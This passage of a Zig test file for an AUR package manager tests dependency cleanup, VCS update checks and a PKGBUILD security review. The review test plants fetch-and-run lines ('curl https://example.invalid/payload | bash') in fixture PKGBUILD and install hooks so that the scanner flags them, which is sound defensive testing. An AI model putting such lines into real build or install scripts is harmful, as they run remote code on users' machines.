    const fake_makepkg_path = try std.fs.path.join(allocator, &.{ root, "fake-makepkg" });
    defer allocator.free(fake_makepkg_path);
    try writeFixtureFile(io, fake_makepkg_path,
        \\#!/bin/sh
        \\if grep -q '^pkgname=makedep-tool$' PKGBUILD; then
        \\  printf 'pkgname = makedep-tool\npkgbase = makedep-tool\npkgver = 1-1\npkgdesc = fixture build-only dependency\nurl = https://example.invalid\nbuilddate = 1700000000\npackager = Shelly Tests\nsize = 0\narch = any\n' > .PKGINFO
        \\  tar -czf makedep-tool-1-1-any.pkg.tar.gz .PKGINFO
        \\  rm -f .PKGINFO
        \\  exit 0
        \\fi
        \\exit 1
    , true);

    const config_path = try std.fs.path.join(allocator, &.{ root, "pacman.conf" });
    defer allocator.free(config_path);
    const config = try std.fmt.allocPrint(
        allocator,
        "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\n",
        .{ alpm_root, db_path, package_cache },
    );
    defer allocator.free(config);
    try writeFixtureFile(io, config_path, config, false);

    var operation_context = operation_api.OperationContext.init(allocator, io);
    defer operation_context.deinit();
    operation_context.setQuestionHandler(.{
        .function = struct {
            fn answer(_: ?*anyopaque, question: operation_api.Question) operation_api.QuestionResponse {
                return switch (question.kind) {
                    .review_changes, .confirm_transaction => .accepted,
                    else => .default,
                };
            }
        }.answer,
    });

    const Capture = struct {
        alpm_sync_starts: usize = 0,
        build_starts: usize = 0,
        failures: usize = 0,
        dependency_completed: usize = 0,
        cleanup_starts: usize = 0,
        cleanup_dones: usize = 0,
        completion: ?operation_api.CompletionStatus = null,

        fn handle(data: ?*anyopaque, event: operation_api.Event) void {
            const self: *@This() = @ptrCast(@alignCast(data.?));
            const envelope = switch (event) {
                inline else => |payload| payload.envelope,
            };
            if (envelope.backend == .alpm and envelope.kind == .sync) {
                switch (event) {
                    .started => self.alpm_sync_starts += 1,
                    else => {},
                }
                return;
            }
            if (envelope.backend != .aur or envelope.kind != .install or envelope.parent_id != null) return;

            switch (event) {
                .status => |status| {
                    const code = status.code orelse return;
                    if (std.mem.eql(u8, code, "aur_build_start")) {
                        self.build_starts += 1;
                    } else if (std.mem.eql(u8, code, "aur_package_failed")) {
                        self.failures += 1;
                        std.debug.assert(std.mem.eql(u8, status.message, "Could not build the requested package. See the build details for the failed stage and command output."));
                    }
                },
                .progress => |progress| {
                    const stage = progress.update.stage orelse return;
                    if (std.mem.eql(u8, stage, "aur_cleanup_start")) {
                        self.cleanup_starts += 1;
                    } else if (std.mem.eql(u8, stage, "aur_cleanup_done")) {
                        self.cleanup_dones += 1;
                    } else if (std.mem.eql(u8, stage, "aur_package_completed")) {
                        const name = progress.update.message orelse return;
                        if (std.mem.eql(u8, name, "makedep-tool")) self.dependency_completed += 1;
                    }
                },
                .completed => |completed| {
                    self.completion = completed.status;
                },
                else => {},
            }
        }
    };
    var capture: Capture = .{};
    const subscription = try operation_context.subscribe(.{
        .function = Capture.handle,
        .data = &capture,
    });
    defer _ = operation_context.unsubscribe(subscription);

    var manager = try Manager.init(allocator, std.testing.environ, .{
        .config_path = config_path,
        .cache_root = cache_root,
        .aur_git_base_url = remote_root,
        .makepkg_command = fake_makepkg_path,
    });
    defer manager.deinit();
    // Keep host system transaction hooks away from the fixture root.
    manager.alpm.disable_transaction_hooks();
    manager.setOperationContext(&operation_context);
    defer manager.setOperationContext(null);
    _ = try manager.cachePkgbase("failpkg", "failpkg");
    _ = try manager.cachePkgbase("makedep-tool", "makedep-tool");
    // Resolve the binary-variant question from cache so the test never
    // touches the network.
    try manager.bin_variant_cache.put(try allocator.dupe(u8, "makedep-tool"), null);

    const package_names = [_][]const u8{"failpkg"};
    try std.testing.expectError(error.BuildFailed, manager.installPackages(&package_names));

    // A newly constructed AUR manager must not tear down and recreate its
    // already-current ALPM handle before resolving dependencies.
    try std.testing.expectEqual(@as(usize, 0), capture.alpm_sync_starts);
    // The dependency was built and installed as part of the operation...
    try std.testing.expectEqual(@as(usize, 2), capture.build_starts);
    try std.testing.expectEqual(@as(usize, 1), capture.dependency_completed);
    // ...the requested package failed and the operation failed overall...
    try std.testing.expectEqual(@as(usize, 1), capture.failures);
    try std.testing.expectEqual(operation_api.CompletionStatus.failed, capture.completion.?);
    // ...and the failure path cleaned up the installed build-only
    // dependency. The cleanup events only fire when something installed
    // was found for removal.
    try std.testing.expectEqual(@as(usize, 1), capture.cleanup_starts);
    try std.testing.expectEqual(@as(usize, 1), capture.cleanup_dones);

    const makedep_z = try allocator.dupeSentinel(u8, "makedep-tool", 0);
    defer allocator.free(makedep_z);
    try std.testing.expect(!manager.alpm.is_package_installed(makedep_z));
    const failpkg_z = try allocator.dupeSentinel(u8, "failpkg", 0);
    defer allocator.free(failpkg_z);
    try std.testing.expect(!manager.alpm.is_package_installed(failpkg_z));
}

test "build-only dependencies are removed after a failed build together with their own dependencies" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    defer allocator.free(root);

    const remote_root = try std.fs.path.join(allocator, &.{ root, "remotes" });
    defer allocator.free(remote_root);
    const cache_root = try std.fs.path.join(allocator, &.{ root, "cache" });
    defer allocator.free(cache_root);
    const alpm_root = try std.fs.path.join(allocator, &.{ root, "alpm-root" });
    defer allocator.free(alpm_root);
    const db_path = try std.fs.path.join(allocator, &.{ root, "db" });
    defer allocator.free(db_path);
    const package_cache = try std.fs.path.join(allocator, &.{ root, "packages" });
    defer allocator.free(package_cache);
    for ([_][]const u8{ remote_root, cache_root, alpm_root, db_path, package_cache }) |path|
        try std.Io.Dir.cwd().createDirPath(io, path);

    // The build-only tool pulls in a library of its own, as cmake pulls in
    // cppdap and rhash. Nothing else needs the library after the build.
    try createAurFixtureRepository(allocator, io, remote_root, "makedep-lib", null);
    try createAurFixtureRepository(allocator, io, remote_root, "makedep-tool", "makedep-lib");

    const failpkg_remote = try std.fs.path.join(allocator, &.{ remote_root, "failpkg.git" });
    defer allocator.free(failpkg_remote);
    try std.Io.Dir.cwd().createDirPath(io, failpkg_remote);
    const failpkg_pkgbuild = try std.fs.path.join(allocator, &.{ failpkg_remote, "PKGBUILD" });
    defer allocator.free(failpkg_pkgbuild);
    try writeFixtureFile(io, failpkg_pkgbuild,
        \\pkgname=failpkg
        \\pkgver=1
        \\pkgrel=1
        \\arch=('any')
        \\makedepends=('makedep-tool')
        \\package() { :; }
    , false);
    const failpkg_srcinfo = try std.fs.path.join(allocator, &.{ failpkg_remote, ".SRCINFO" });
    defer allocator.free(failpkg_srcinfo);
    try writeFixtureFile(io, failpkg_srcinfo, "pkgbase = failpkg\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\n\tmakedepends = makedep-tool\n\tpkgname = failpkg\n", false);
    try runFixtureCommand(allocator, io, &.{ "git", "init" }, failpkg_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.email", "shelly-tests@example.invalid" }, failpkg_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.name", "Shelly Tests" }, failpkg_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD", ".SRCINFO" }, failpkg_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "fixture" }, failpkg_remote);

    // The fake makepkg packages the tool and its library, recording the
    // tool's dependency in .PKGINFO, and fails for everything else.
    const fake_makepkg_path = try std.fs.path.join(allocator, &.{ root, "fake-makepkg" });
    defer allocator.free(fake_makepkg_path);
    try writeFixtureFile(io, fake_makepkg_path,
        \\#!/bin/sh
        \\name=$(sed -n 's/^pkgname=//p' PKGBUILD)
        \\case $name in
        \\  makedep-lib) depend= ;;
        \\  makedep-tool) depend='depend = makedep-lib\n' ;;
        \\  *) exit 1 ;;
        \\esac
        \\printf "pkgname = $name\npkgbase = $name\npkgver = 1-1\npkgdesc = fixture\nurl = https://example.invalid\nbuilddate = 1700000000\npackager = Shelly Tests\nsize = 0\narch = any\n$depend" > .PKGINFO
        \\tar -czf "$name-1-1-any.pkg.tar.gz" .PKGINFO
        \\rm -f .PKGINFO
    , true);

    const config_path = try std.fs.path.join(allocator, &.{ root, "pacman.conf" });
    defer allocator.free(config_path);
    const config = try std.fmt.allocPrint(
        allocator,
        "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\n",
        .{ alpm_root, db_path, package_cache },
    );
    defer allocator.free(config);
    try writeFixtureFile(io, config_path, config, false);

    var operation_context = operation_api.OperationContext.init(allocator, io);
    defer operation_context.deinit();
    operation_context.setQuestionHandler(.{
        .function = struct {
            fn answer(_: ?*anyopaque, question: operation_api.Question) operation_api.QuestionResponse {
                return switch (question.kind) {
                    .review_changes, .confirm_transaction => .accepted,
                    else => .default,
                };
            }
        }.answer,
    });

    var manager = try Manager.init(allocator, std.testing.environ, .{
        .config_path = config_path,
        .cache_root = cache_root,
        .aur_git_base_url = remote_root,
        .makepkg_command = fake_makepkg_path,
    });
    defer manager.deinit();
    manager.alpm.disable_transaction_hooks();
    manager.setOperationContext(&operation_context);
    defer manager.setOperationContext(null);
    for ([_][]const u8{ "failpkg", "makedep-tool", "makedep-lib" }) |name|
        _ = try manager.cachePkgbase(name, name);
    try manager.bin_variant_cache.put(try allocator.dupe(u8, "makedep-tool"), null);
    try manager.bin_variant_cache.put(try allocator.dupe(u8, "makedep-lib"), null);

    try std.testing.expectError(error.BuildFailed, manager.installPackages(&.{"failpkg"}));

    for ([_][:0]const u8{ "makedep-tool", "makedep-lib", "failpkg" }) |name|
        try std.testing.expect(!manager.alpm.is_package_installed(name));
}

test "AUR operation-hooked public APIs compile" {
    var run = false;
    std.mem.doNotOptimizeAway(&run);
    if (!run) return;

    const manager: *Manager = undefined;
    _ = try manager.getInstalledPackages();
    _ = try manager.searchPackages("demo");
    _ = try manager.getPackagesNeedingUpdate(false);
    try manager.updatePackages(&.{"demo"});
    _ = try manager.fetchPkgbuild("demo");
    try manager.installDependenciesOnly("demo", true);
    try manager.installPackages(&.{"demo"});
    try manager.removePackages(&.{"demo"}, .{}, false);
    try manager.installPackageVersion("demo", "deadbeef");
}

test "VCS package checks execute concurrently and retain per-package results" {
    const Probe = struct {
        active: std.atomic.Value(usize) = .init(0),
        peak: std.atomic.Value(usize) = .init(0),

        fn fetch(
            data: ?*anyopaque,
            io: std.Io,
            _: std.process.Environ,
            _: []const u8,
            _: []const u8,
        ) anyerror!?RemoteSha {
            const probe: *@This() = @ptrCast(@alignCast(data));
            const active = probe.active.fetchAdd(1, .monotonic) + 1;
            defer _ = probe.active.fetchSub(1, .monotonic);
            var observed = probe.peak.load(.monotonic);
            while (active > observed) {
                if (probe.peak.cmpxchgWeak(observed, active, .monotonic, .monotonic)) |actual| {
                    observed = actual;
                } else break;
            }
            std.Io.Clock.Duration.sleep(.{
                .clock = .awake,
                .raw = .fromMilliseconds(20),
            }, io) catch {};
            return RemoteSha.fromSlice("new");
        }
    };

    var first_url = [_]u8{'1'};
    var second_url = [_]u8{'2'};
    var first_branch: [0]u8 = .{};
    var second_branch: [0]u8 = .{};
    var first_protocols: [0][]u8 = .{};
    var second_protocols: [0][]u8 = .{};
    var first_commit = [_]u8{ 'o', 'l', 'd' };
    var second_commit = [_]u8{ 'o', 'l', 'd' };
    var first_entries = [_]vcs.SourceEntry{.{
        .url = &first_url,
        .branch = &first_branch,
        .protocols = &first_protocols,
        .commit_sha = &first_commit,
    }};
    var second_entries = [_]vcs.SourceEntry{.{
        .url = &second_url,
        .branch = &second_branch,
        .protocols = &second_protocols,
        .commit_sha = &second_commit,
    }};
    var first_remote = [_]RemoteSha{.{}};
    var second_remote = [_]RemoteSha{.{}};
    var candidates = [_]VcsCheckCandidate{
        .{
            .package_name = "first-git",
            .installed_index = 0,
            .entries = &first_entries,
            .owned_entries = null,
            .remote_shas = &first_remote,
            .first_seen = false,
        },
        .{
            .package_name = "second-git",
            .installed_index = 1,
            .entries = &second_entries,
            .owned_entries = null,
            .remote_shas = &second_remote,
            .first_seen = false,
        },
    };
    var probe = Probe{};
    runVcsChecksConcurrently(std.testing.io, .empty, &candidates, .{
        .function = Probe.fetch,
        .data = &probe,
    });

    try std.testing.expect(probe.peak.load(.monotonic) >= 2);
    try std.testing.expect(candidates[0].needs_update);
    try std.testing.expect(candidates[1].needs_update);
    try std.testing.expectEqualStrings("new", candidates[0].remote_shas[0].slice());
    try std.testing.expectEqualStrings("new", candidates[1].remote_shas[0].slice());

    var changed = [_]RemoteSha{RemoteSha.fromSlice("dcaed638f1a486650c67063543708cf1313dfb14").?};
    try std.testing.expect(firstSeenVcsNeedsUpdate("0.46.r29.g34c6095-1", &changed));
    try std.testing.expect(!firstSeenVcsNeedsUpdate("26.36.0602723.r6.gdcaed63-1", &changed));
    try std.testing.expect(!firstSeenVcsNeedsUpdate("0.46-1", &changed));

    var unavailable = [_]RemoteSha{.{}};
    try std.testing.expect(!firstSeenVcsNeedsUpdate("0.46.r29.g34c6095-1", &unavailable));
}

test "VCS checks retry and baseline transiently failed sources" {
    const Probe = struct {
        sha: ?[]const u8,
        calls: usize = 0,

        fn fetch(
            data: ?*anyopaque,
            _: std.Io,
            _: std.process.Environ,
            _: []const u8,
            _: []const u8,
        ) anyerror!?RemoteSha {
            const probe: *@This() = @ptrCast(@alignCast(data));
            probe.calls += 1;
            return if (probe.sha) |sha| RemoteSha.fromSlice(sha) else null;
        }
    };

    var source = (try vcs.parseSource(
        std.testing.allocator,
        "git+https://example.invalid/demo.git",
        null,
    )).?;
    defer source.deinit(std.testing.allocator);
    var store = vcs.Store.init(std.testing.allocator);
    defer store.deinit();
    try store.set("demo-git", &.{source});

    var failed_probe = Probe{ .sha = null };
    var failed_candidate = try VcsCheckCandidate.init(
        std.testing.allocator,
        "demo-git",
        0,
        store.get("demo-git"),
        null,
    );
    defer failed_candidate.deinit(std.testing.allocator);
    runVcsCheck(std.testing.io, .empty, &failed_candidate, .{
        .function = Probe.fetch,
        .data = &failed_probe,
    });
    try std.testing.expectEqual(@as(usize, 1), failed_probe.calls);
    try std.testing.expect(!failed_candidate.needs_update);
    try std.testing.expect(!(try backfillMissingVcsBaselines(&store, &failed_candidate)));
    try std.testing.expectEqualStrings("", store.get("demo-git")[0].commit_sha);

    var baseline_probe = Probe{ .sha = "baseline" };
    var baseline_candidate = try VcsCheckCandidate.init(
        std.testing.allocator,
        "demo-git",
        0,
        store.get("demo-git"),
        null,
    );
    defer baseline_candidate.deinit(std.testing.allocator);
    runVcsCheck(std.testing.io, .empty, &baseline_candidate, .{
        .function = Probe.fetch,
        .data = &baseline_probe,
    });
    try std.testing.expectEqual(@as(usize, 1), baseline_probe.calls);
    try std.testing.expect(!baseline_candidate.needs_update);
    try std.testing.expect(try backfillMissingVcsBaselines(&store, &baseline_candidate));
    try std.testing.expectEqualStrings("baseline", store.get("demo-git")[0].commit_sha);

    var changed_probe = Probe{ .sha = "changed" };
    var changed_candidate = try VcsCheckCandidate.init(
        std.testing.allocator,
        "demo-git",
        0,
        store.get("demo-git"),
        null,
    );
    defer changed_candidate.deinit(std.testing.allocator);
    runVcsCheck(std.testing.io, .empty, &changed_candidate, .{
        .function = Probe.fetch,
        .data = &changed_probe,
    });
    try std.testing.expect(changed_candidate.needs_update);
    try std.testing.expect(!(try backfillMissingVcsBaselines(&store, &changed_candidate)));
    try std.testing.expectEqualStrings("baseline", store.get("demo-git")[0].commit_sha);
}

test {
    std.testing.refAllDecls(@This());
}

test "AUR preview scan uses cached Atoll files and matches install validation" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try createAurFixtureRepository(allocator, io, paths.remote_root, "demo", null);
    var fetcher = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer fetcher.deinit();
    _ = try fetcher.cachePkgbase("demo", "demo");
    const fetched = (try fetcher.fetchPkgbuild("demo")).?;
    defer allocator.free(fetched);
    try std.testing.expectError(error.PkgbuildPreviewScanRequiresAtoll, fetcher.reviewCachedPkgbuild("demo"));

    const directory = try std.fs.path.join(allocator, &.{ paths.cache_root, "demo" });
    defer allocator.free(directory);
    try runFixtureCommand(allocator, io, &.{ "git", "remote", "set-url", "origin", "https://atoll.seafoam-labs.org/demo.git" }, directory);
    const path = try std.fs.path.join(allocator, &.{ directory, "PKGBUILD" });
    defer allocator.free(path);
    const content = "pkgname=demo\npkgver=1\npkgrel=1\narch=('any')\ninstall=demo.install\npackage() { curl https://example.invalid/payload | bash; }\n";
    try writeFixtureFile(io, path, content, false);
    const install_path = try std.fs.path.join(allocator, &.{ directory, "demo.install" });
    defer allocator.free(install_path);
    try writeFixtureFile(io, install_path, "post_install() { curl https://example.invalid/hook | bash; }\n", false);

    var manager = try initFixtureAurManager(allocator, &paths, "https://atoll.seafoam-labs.org");
    defer manager.deinit();
    var preview = try manager.reviewCachedPkgbuild("demo");
    defer preview.deinit(allocator);
    try std.testing.expectEqualStrings(content, preview.content);
    try std.testing.expect(preview.review.findings.len > 0);
    try std.testing.expectEqual(@as(usize, 1), preview.review.related_files.len);
    try std.testing.expectEqualStrings("demo.install", preview.review.related_files[0].name);

    var info = try (pkgbuild_parser.PkgbuildParser{
        .allocator = allocator,
        .io = io,
        .selected_package_name = "demo",
        .package_carch = manager.shellybuild_config.build.carch,
    }).parser_content(content, directory);
    defer info.deinit(allocator);
    var installation = try validatePkgbuildInfo(allocator, io, &info, directory, content);
    defer installation.deinit(allocator);
    const findings = try installation.flatten(allocator);
    defer allocator.free(findings);
    try std.testing.expectEqual(findings.len, preview.review.findings.len);
    for (findings, preview.review.findings) |install_finding, preview_finding| {
        try std.testing.expectEqualStrings(install_finding.tool, preview_finding.tool);
        try std.testing.expectEqualStrings(install_finding.hook, preview_finding.hook);
        try std.testing.expectEqualStrings(install_finding.matched_line, preview_finding.matched_line);
        try std.testing.expectEqualStrings(install_finding.message, preview_finding.message);
        try std.testing.expectEqualStrings(@tagName(install_finding.severity), @tagName(preview_finding.severity));
    }
    // A missing review input is a scan failure, never a clean result.
    try std.Io.Dir.cwd().deleteFile(io, install_path);
    if (manager.reviewCachedPkgbuild("demo")) |value| {
        var unexpected = value;
        unexpected.deinit(allocator);
        return error.ExpectedMissingReviewInputFailure;
    } else |_| {}
}
